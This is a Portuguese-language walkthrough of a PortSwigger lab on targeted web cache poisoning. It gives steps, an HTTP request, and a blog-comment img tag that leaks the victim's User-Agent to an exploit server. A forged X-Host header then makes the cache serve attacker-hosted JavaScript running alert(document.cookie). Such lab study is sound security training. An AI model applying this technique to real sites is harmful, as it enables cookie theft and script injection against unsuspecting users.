# Lab 04 — Targeted Web Cache Poisoning Using an Unknown Header

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-targeted-using-an-unknown-header  
**Categoria:** Web Cache Poisoning

## Objetivo
Envenenas o cache direcionado ao subconjunto específico de usuários que inclui a vítima alvo, executando `alert(document.cookie)`.

## Vulnerabilidade
Um header desconhecido (`X-Host`) é usado para gerar URLs. A vítima usa um User-Agent específico e o cache varia por User-Agent (header `Vary: User-Agent`), portanto o envenenamento deve ser feito com o User-Agent exato da vítima para que ela receba a resposta envenenada.

## Passos para resolver
1. Carregue a página inicial com Burp ativo
2. Use o Param Miner: clique direito na requisição GET > "Guess headers"
3. Aguarde o Param Miner identificar o header `X-Host`
4. No Repeater, adicione `X-Host: example.com` com cache-buster e confirme que a URL é usada em `/resources/js/tracking.js`
5. Configure exploit server com `/resources/js/tracking.js` contendo `alert(document.cookie)`
6. Identifique o User-Agent da vítima: poste um comentário no blog contendo `<img src="https://SEU-EXPLOIT-SERVER.net/foo" />`
7. Verifique o access log do exploit server para encontrar requisições de outros User-Agents
8. Copie o User-Agent da vítima
9. No Repeater, configure `X-Host: EXPLOIT-SERVER-ID.exploit-server.net` e `User-Agent: [User-Agent da vítima copiado]`
10. Remova o cache-buster e reenvie até o cache ser envenenado para esse User-Agent

## Payload
```http
GET / HTTP/1.1
Host: LAB-ID.web-security-academy.net
X-Host: EXPLOIT-SERVER-ID.exploit-server.net
User-Agent: [User-Agent capturado da vítima]

```

## Por que funciona
O servidor usa `X-Host` (unkeyed) para gerar URLs absolutas do JavaScript. O header `Vary: User-Agent` faz com que o cache armazene entradas separadas por User-Agent. Ao envenenar com o User-Agent exato da vítima, somente ela receberá a resposta envenenada, tornando o ataque direcionado. O script malicioso do exploit server é carregado e executa `alert(document.cookie)`.
